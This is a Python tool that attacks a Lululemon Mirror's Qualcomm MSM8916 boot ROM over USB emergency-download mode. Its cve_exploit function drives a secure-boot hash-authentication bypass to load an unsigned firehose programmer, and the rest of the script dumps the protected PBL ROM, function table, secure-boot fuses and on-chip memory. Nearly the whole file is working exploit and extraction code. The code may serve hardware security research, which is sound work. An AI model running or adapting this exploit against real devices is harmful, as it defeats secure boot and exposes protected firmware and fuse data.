#!/usr/bin/env python3
"""
PBL RECON — Dump and analyze MSM8916 PBL via firehose peek
============================================================
Lululemon Mirror (IFC-6309 / APQ8016E / MSM8916)

Uses CVE-2026-25262 exploit to load firehose, then peeks PBL ROM
at 0x100000+ to find:
  1. Reset vector and entry points
  2. Page table base address
  3. SBL1 auth functions (hashAuth, hashCheck)
  4. Jump-to-SBL1 address (pbl_jmp_to_sbl)
  5. Function table structure

This script is READ-ONLY: firehose peek only, no writes.

Usage:
  sudo python3 -u -I pbl_recon.py
"""

import struct, time, sys, hashlib, os, argparse
import usb.core, usb.util

_SCRIPT_DIR = os.path.dirname(os.path.abspath(__file__))
_REPO_ROOT = os.path.normpath(os.path.join(_SCRIPT_DIR, "..", ".."))

VID, PID = 0x05c6, 0x9008
STAGE1 = os.path.join(_REPO_ROOT, "payloads", "stage1.bin")
STAGE2 = os.path.join(_REPO_ROOT, "payloads", "stage2.bin")

OUTPUT_DIR = os.path.join(_REPO_ROOT, "output", "pbl-recon")

# Known MSM8916 PBL addresses (from ftab.c / CVE exploit)
PBL_BASE = 0x100000
PBL_SIZE = 0x20000  # 128KB — typical MSM8916 PBL ROM
FTAB_BASE = 0x08003014  # PBL function table in OCIMEM
FTAB_SIZE = 0x48  # 18 entries * 4 bytes

# OCIMEM range for page table hunting
OCIMEM_BASE = 0x08000000
OCIMEM_SIZE = 0x60000  # 384KB

# SRAM
SRAM_BASE = 0x00200000
SRAM_SIZE = 0x40000  # 256KB

# Security control block (for QFPROM/fuse check)
SEC_CTRL_BASE = 0x00058000


def find_edl_device():
    dev = usb.core.find(idVendor=VID, idProduct=PID)
    if not dev:
        print("ERROR: No EDL device found!")
        sys.exit(1)
    print("  Found: bus %d addr %d" % (dev.bus, dev.address))
    for c in dev:
        for i in c:
            try:
                if dev.is_kernel_driver_active(i.bInterfaceNumber):
                    dev.detach_kernel_driver(i.bInterfaceNumber)
            except: pass
    try: dev.set_configuration()
    except: pass
    try: usb.util.claim_interface(dev, 0)
    except: pass
    cfg = dev.get_active_configuration()
    intf = cfg[(0, 0)]
    eo = usb.util.find_descriptor(intf, custom_match=lambda e: usb.util.endpoint_direction(e.bEndpointAddress) == usb.util.ENDPOINT_OUT)
    ei = usb.util.find_descriptor(intf, custom_match=lambda e: usb.util.endpoint_direction(e.bEndpointAddress) == usb.util.ENDPOINT_IN)
    return dev, eo, ei


def rd(ei, t=5000):
    try: return bytes(ei.read(4096, timeout=t))
    except: return None


def wr(eo, d, t=10000):
    for a in range(3):
        try: eo.write(d, timeout=t); return True
        except usb.core.USBTimeoutError: time.sleep(0.5)
        except: return False
    return False


def hello_resp(mode, ver=2, compat=1):
    return struct.pack("<IIIIIIIIIIII", 0x02, 0x30, ver, compat, 0, mode, 1, 2, 3, 4, 5, 6)


def fh_read(ei, t=2000):
    try:
        d = bytes(ei.read(65536, timeout=t))
        if d: return d.decode("utf-8", errors="replace")
    except: pass
    return None


def fh_drain(ei):
    while True:
        r = fh_read(ei, 500)
        if not r: break


def sahara_hello(ei):
    pkt = rd(ei, 8000)
    if not pkt or len(pkt) < 24:
        print("ERROR: No HELLO"); sys.exit(1)
    ver = struct.unpack_from("<I", pkt, 8)[0]
    mode = struct.unpack_from("<I", pkt, 20)[0]
    compat = struct.unpack_from("<I", pkt, 12)[0]
    print("  HELLO: mode=%d ver=%d compat=%d" % (mode, ver, compat))
    if mode != 0:
        print("ERROR: mode=%d, need 0. D+ short required." % mode)
        sys.exit(1)
    return ver, compat


def cve_exploit(eo, ei, ver, compat):
    s1 = open(STAGE1, "rb").read()
    s2 = open(STAGE2, "rb").read()
    print("  Stage 1: PBL hash auth bypass...", flush=True)
    wr(eo, hello_resp(0, ver, compat))
    while True:
        resp = rd(ei, 15000)
        if not resp: break
        cmd = struct.unpack_from("<I", resp, 0)[0]
        if cmd == 0x03:
            _, offset, length = struct.unpack_from("<III", resp, 8)
            if offset >= 0x1000:
                chunk = s1[offset:offset + min(length, 72)]
            else:
                chunk = s1[offset:offset + length]
            wr(eo, chunk)
            time.sleep(0.02)
        elif cmd == 0x04:
            st = struct.unpack_from("<I", resp, 12)[0] if len(resp) >= 16 else -1
            print("    END_TRANSFER status=0x%x" % st, flush=True)
            break
    wr(eo, struct.pack("<II", 0x07, 8))
    time.sleep(1)
    for _ in range(10):
        resp = rd(ei, 5000)
        if not resp: break
        if struct.unpack_from("<I", resp, 0)[0] == 0x01: break
    print("  Stage 2: Loading firehose...", flush=True)
    wr(eo, hello_resp(0, ver, compat))
    while True:
        resp = rd(ei, 15000)
        if not resp: break
        cmd = struct.unpack_from("<I", resp, 0)[0]
        if cmd == 0x03:
            offset = struct.unpack_from("<I", resp, 12)[0]
            length = struct.unpack_from("<I", resp, 16)[0]
            chunk = s2[offset:offset + length]
            if len(chunk) < length:
                chunk += b"\xff" * (length - len(chunk))
            wr(eo, chunk)
            time.sleep(0.01)
        elif cmd == 0x04:
            st = struct.unpack_from("<I", resp, 12)[0] if len(resp) >= 16 else -1
            print("    END_TRANSFER status=0x%x" % st, flush=True)
            if st == 0:
                wr(eo, struct.pack("<II", 0x05, 8))
                rd(ei, 5000)
            break
    time.sleep(3)
    fh_drain(ei)
    print("  Exploit complete.", flush=True)


def configure_firehose(eo, ei):
    cfgx = "<?xml version=\"1.0\" ?><data><configure MemoryName=\"eMMC\" Verbose=\"0\" AlwaysValidate=\"0\" MaxDigestTableSizeInBytes=\"2048\" MaxPayloadSizeToTargetInBytes=\"16384\" ZlpAwareHost=\"1\" SkipStorageInit=\"0\" /></data>"
    configured = False
    for attempt in range(5):
        fh_drain(ei)
        time.sleep(0.5)
        wr(eo, cfgx.encode(), 30000)
        time.sleep(1)
        for _ in range(15):
            r = fh_read(ei, 3000)
            if r and "ACK" in r:
                configured = True; break
        if configured: break
        time.sleep(2)
    if not configured:
        print("FATAL: Firehose configure failed!"); sys.exit(1)
    print("  Firehose configured.", flush=True)
    fh_drain(ei)


def peek(eo, ei, addr, size):
    """Read memory via firehose peek."""
    fh_drain(ei)
    time.sleep(0.2)
    px = "<?xml version=\"1.0\" ?><data><peek address64=\"0x%x\" SizeInBytes=\"%d\" /></data>" % (addr, size)
    wr(eo, px.encode(), 30000)
    time.sleep(0.3)
    data = b""
    empties = 0
    got_ack = False
    while empties < 15:
        try:
            chunk = bytes(ei.read(65536, timeout=5000))
            if chunk:
                try:
                    text = chunk.decode("utf-8", errors="strict")
                    if "response value=" in text:
                        got_ack = "ACK" in text
                        break
                except:
                    pass
                data += chunk
                empties = 0
            else:
                empties += 1
        except:
            empties += 1
    # Drain any trailing response
    for _ in range(5):
        r = fh_read(ei, 1000)
        if not r: break
        if "ACK" in r: got_ack = True
    return data[:size] if len(data) >= size else data


def peek_region(eo, ei, base, total_size, chunk_size=4096, label=""):
    """Read a large memory region in chunks."""
    data = b""
    for off in range(0, total_size, chunk_size):
        sz = min(chunk_size, total_size - off)
        addr = base + off
        chunk = peek(eo, ei, addr, sz)
        if not chunk or len(chunk) == 0:
            print("    PEEK FAILED at 0x%x" % addr)
            data += b"\x00" * sz
        else:
            if len(chunk) < sz:
                chunk += b"\x00" * (sz - len(chunk))
            data += chunk
        if off % (chunk_size * 8) == 0 and label:
            print("    %s: 0x%x / 0x%x (%d%%)" % (label, off, total_size, 100*off//total_size), flush=True)
    return data


def analyze_pbl(data, base):
    """Analyze PBL dump for key structures."""
    print("\n" + "=" * 60)
    print("PBL ANALYSIS (base=0x%x, size=0x%x)" % (base, len(data)))
    print("=" * 60)

    # Reset vector table (ARM32: first 8 words at base)
    print("\nReset vector table:")
    for i in range(8):
        off = i * 4
        val = struct.unpack_from("<I", data, off)[0]
        names = ["reset", "undef", "svc", "prefetch_abort",
                 "data_abort", "reserved", "irq", "fiq"]
        print("  [%d] %s: 0x%08x" % (i, names[i], val))

    # Find BX/BLX patterns near reset
    print("\nFirst 32 instructions at reset:")
    for i in range(32):
        off = i * 4
        insn = struct.unpack_from("<I", data, off)[0]
        va = base + off
        # Decode ARM branch
        if (insn & 0x0F000000) == 0x0A000000:  # B
            offset_val = insn & 0x00FFFFFF
            if offset_val & 0x800000: offset_val -= 0x1000000
            target = va + 8 + (offset_val << 2)
            print("  0x%08x: %08x  B  0x%08x" % (va, insn, target))
        elif (insn & 0x0F000000) == 0x0B000000:  # BL
            offset_val = insn & 0x00FFFFFF
            if offset_val & 0x800000: offset_val -= 0x1000000
            target = va + 8 + (offset_val << 2)
            print("  0x%08x: %08x  BL 0x%08x" % (va, insn, target))
        else:
            print("  0x%08x: %08x" % (va, insn))

    # Find MCR p15 instructions (page table setup, SCTLR, VBAR, DACR)
    print("\nMCR/MRC p15 instructions (page table, SCTLR, VBAR, DACR):")
    mcr_count = 0
    for i in range(len(data) // 4):
        insn = struct.unpack_from("<I", data, i * 4)[0]
        if (insn & 0x0F100010) == 0x0E000010:  # MCR
            va = base + i * 4
            crn = (insn >> 16) & 0xF
            crm = insn & 0xF
            op1 = (insn >> 21) & 7
            op2 = (insn >> 5) & 7
            rd = (insn >> 12) & 0xF
            cond = (insn >> 28) & 0xF
            is_mcr = True
            # Key registers:
            desc = ""
            if crn == 1 and crm == 0 and op1 == 0 and op2 == 0: desc = "SCTLR (MMU enable)"
            elif crn == 2 and crm == 0 and op1 == 0: desc = "TTBR0 (page table base!)"
            elif crn == 2 and crm == 0 and op1 == 0 and op2 == 1: desc = "TTBR1"
            elif crn == 3 and crm == 0 and op1 == 0 and op2 == 0: desc = "DACR (domain access)"
            elif crn == 12 and crm == 0 and op1 == 0 and op2 == 0: desc = "VBAR (vector base)"
            elif crn == 8: desc = "TLB invalidate"
            if desc:
                print("  0x%08x: MCR p15,%d,r%d,c%d,c%d,%d  — %s" % (va, op1, rd, crn, crm, op2, desc))
                mcr_count += 1
        elif (insn & 0x0F100010) == 0x0E100010:  # MRC
            va = base + i * 4
            crn = (insn >> 16) & 0xF
            crm = insn & 0xF
            op1 = (insn >> 21) & 7
            op2 = (insn >> 5) & 7
            rd = (insn >> 12) & 0xF
            desc = ""
            if crn == 1 and crm == 0 and op1 == 0 and op2 == 0: desc = "SCTLR read"
            elif crn == 2 and crm == 0 and op1 == 0: desc = "TTBR0 read (page table base!)"
            elif crn == 12 and crm == 0 and op1 == 0 and op2 == 0: desc = "VBAR read"
            if desc:
                print("  0x%08x: MRC p15,%d,r%d,c%d,c%d,%d  — %s" % (va, op1, rd, crn, crm, op2, desc))
                mcr_count += 1
    print("  Total MCR/MRC p15 instructions found: %d" % mcr_count)

    # Find LDR PC patterns (function pointer calls, jump tables)
    print("\nSearching for PBL string references...")
    strings_found = []
    for pat in [b"pbl_", b"sahara", b"authenticate", b"hash", b"sbl",
                b"secure", b"boot_rom", b"auth", b"cert", b"jump"]:
        pos = 0
        while True:
            pos = data.lower().find(pat.lower(), pos)
            if pos == -1: break
            ctx = data[pos:pos+40].split(b"\x00")[0]
            try:
                s = ctx.decode("ascii")
                strings_found.append((base + pos, s))
            except: pass
            pos += 1
    for addr, s in sorted(strings_found):
        print("  0x%08x: \"%s\"" % (addr, s))


def analyze_ftab(data, base):
    """Analyze PBL function table."""
    print("\n" + "=" * 60)
    print("PBL FUNCTION TABLE (base=0x%x)" % base)
    print("=" * 60)
    names = [
        "unknown_0", "unknown_1", "sahara_rst_cb1", "sahara_poll",
        "j_stream_read", "unknown_5", "constFunc_512", "sahara_rst_cb2",
        "j_validate_Seg_addr", "sahara_getOEMInfo", "getMaxPayload",
        "j_memcpy", "j_memset", "valid_certSeg_addr", "unknown_14",
        "unknown_15", "sahara_PFCheck", "sahara_hashCheck", "sahara_hashAuth"
    ]
    for i in range(len(data) // 4):
        val = struct.unpack_from("<I", data, i * 4)[0]
        name = names[i] if i < len(names) else "entry_%d" % i
        print("  [%2d] 0x%08x + %02x: 0x%08x  %s" % (i, base, i*4, val, name))


def main():
    parser = argparse.ArgumentParser(description="PBL RECON — MSM8916 PBL analysis via firehose peek")
    parser.add_argument("--payload-dir", default=os.path.join(_REPO_ROOT, "payloads"),
                        help="Directory containing stage1.bin and stage2.bin")
    parser.add_argument("--output-dir", default=os.path.join(_REPO_ROOT, "output"),
                        help="Directory for output files")
    args = parser.parse_args()

    global STAGE1, STAGE2, OUTPUT_DIR
    STAGE1 = os.path.join(args.payload_dir, "stage1.bin")
    STAGE2 = os.path.join(args.payload_dir, "stage2.bin")
    OUTPUT_DIR = os.path.join(args.output_dir, "pbl-recon")

    os.makedirs(OUTPUT_DIR, exist_ok=True)

    print("=" * 60)
    print("  PBL RECON — MSM8916 PBL analysis via firehose peek")
    print("  READ ONLY: peek only, no writes")
    print("=" * 60)
    print()

    _dev, eo, ei = find_edl_device()
    ver, compat = sahara_hello(ei)
    cve_exploit(eo, ei, ver, compat)
    configure_firehose(eo, ei)

    # 1. Read PBL function table (small, known location)
    print("\n[1] Reading PBL function table at 0x%x..." % FTAB_BASE)
    ftab_data = peek(eo, ei, FTAB_BASE - 4, FTAB_SIZE + 8)
    if ftab_data and len(ftab_data) >= FTAB_SIZE:
        with open(os.path.join(OUTPUT_DIR, "ftab.bin"), "wb") as f:
            f.write(ftab_data)
        analyze_ftab(ftab_data[4:], FTAB_BASE)
    else:
        print("  FAILED to read function table")

    # 2. Dump PBL ROM
    print("\n[2] Dumping PBL ROM at 0x%x (0x%x bytes)..." % (PBL_BASE, PBL_SIZE))
    pbl_data = peek_region(eo, ei, PBL_BASE, PBL_SIZE, label="PBL")
    if pbl_data:
        pbl_path = os.path.join(OUTPUT_DIR, "pbl_rom.bin")
        with open(pbl_path, "wb") as f:
            f.write(pbl_data)
        print("  Saved: %s (%d bytes, md5=%s)" % (pbl_path, len(pbl_data), hashlib.md5(pbl_data).hexdigest()))
        analyze_pbl(pbl_data, PBL_BASE)

    # 3. Read QFPROM secure boot fuses (the definitive test!)
    print("\n[3] Reading QFPROM secure boot fuses at 0x%x..." % SEC_CTRL_BASE)
    # MSM8916 SECURITY_CONTROL offsets (from TRM):
    # OEM_CONFIG: 0x000  OEM_CONFIG1: 0x004
    # SERIAL_NUM: 0x008  
    # Secure boot enable and OEM PK hash are at specific offsets
    fuse_data = peek(eo, ei, SEC_CTRL_BASE, 256)
    if fuse_data:
        fuse_path = os.path.join(OUTPUT_DIR, "sec_ctrl.bin")
        with open(fuse_path, "wb") as f:
            f.write(fuse_data)
        print("  First 64 bytes:")
        for i in range(0, min(64, len(fuse_data)), 4):
            val = struct.unpack_from("<I", fuse_data, i)[0]
            print("    0x%08x + 0x%02x: 0x%08x" % (SEC_CTRL_BASE, i, val))

    # 4. Peek the OCIMEM area where page tables likely live
    # On MSM8916, PBL page tables are typically in OCIMEM
    print("\n[4] Scanning OCIMEM for page tables...")
    # Page table base is set via TTBR0 MCR — but we can search for L1 table signatures
    # L1 table: 4096 entries * 4 bytes = 16KB, 16KB-aligned
    # Scan key OCIMEM regions
    for scan_base in [0x08000000, 0x08040000, 0x08050000]:
        pt_data = peek(eo, ei, scan_base, 256)
        if pt_data:
            print("  0x%08x: %s..." % (scan_base, pt_data[:32].hex()))

    # 5. Power off safely
    print("\n[5] Power off...")
    fh_drain(ei)
    time.sleep(0.5)
    eo.write("<?xml version=\"1.0\" ?><data><power value=\"off\" /></data>".encode(), timeout=10000)
    for _ in range(10):
        r = fh_read(ei, 3000)
        if r and "ACK" in r:
            print("  Power OFF: ACK"); break
    print("\nDone. Dumps saved to: %s" % OUTPUT_DIR)


if __name__ == "__main__":
    main()
